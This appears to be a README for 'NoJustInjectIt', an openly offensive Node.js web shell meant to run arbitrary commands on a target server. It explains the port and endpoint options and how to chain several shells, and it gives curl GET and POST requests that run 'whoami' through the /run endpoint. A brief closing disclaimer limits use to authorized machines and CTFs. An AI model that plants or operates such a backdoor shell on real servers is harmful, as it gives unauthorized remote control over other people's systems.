# With this simple shell, you can execute arbitrary commands on the target server. You just need to specify two parameters.

# Installation

To install, run:

```
npm install express child_process
```

Next, let's get started with the commands:

```
node noJustInjectIt.js --port 4444
```

The --port (-p) parameter specifies the port itself. We can specify any port, but if you don't specify one, NoJustInjectIt uses port 3000 by default.

```
node noJustInjectIt.js --endpoint "code"
```

The --endpoint (-e) parameter specifies the endpoint on which we'll run arbitrary commands. By default, NoJustInjectIt uses the /run endpoint.

The shell itself supports both GET and POST requests. You can also combine shells by specifying different ports and endpoints:

```
node noJustInjectIt.js --port 4567 --endpoint "shell"
```

We can change two parameters simultaneously.

How to execute commands

For a GET request, we simply open a browser. If you launched the shell without parameters, the GET request would look like this:

http://127.0.0.1:3000/run?cmd=whoami

We can also do this without using a browser, using the curl utility:

```
curl "http://127.0.0.1:3000/run?cmd=whoami"
```


NoJustInjectIt also supports POST requests. Here, you can't execute the request without curl:


```
curl -X POST http://localhost:3000/run -H "Content-Type: application/json" -d '{"cmd": "whoami"}'
```


This request will execute the whoami command on the target machine.

# Ethical Considerations

The shell is intended for educational purposes only. You can only test it on machines you have legal access to, as well as at various CTF competitions.
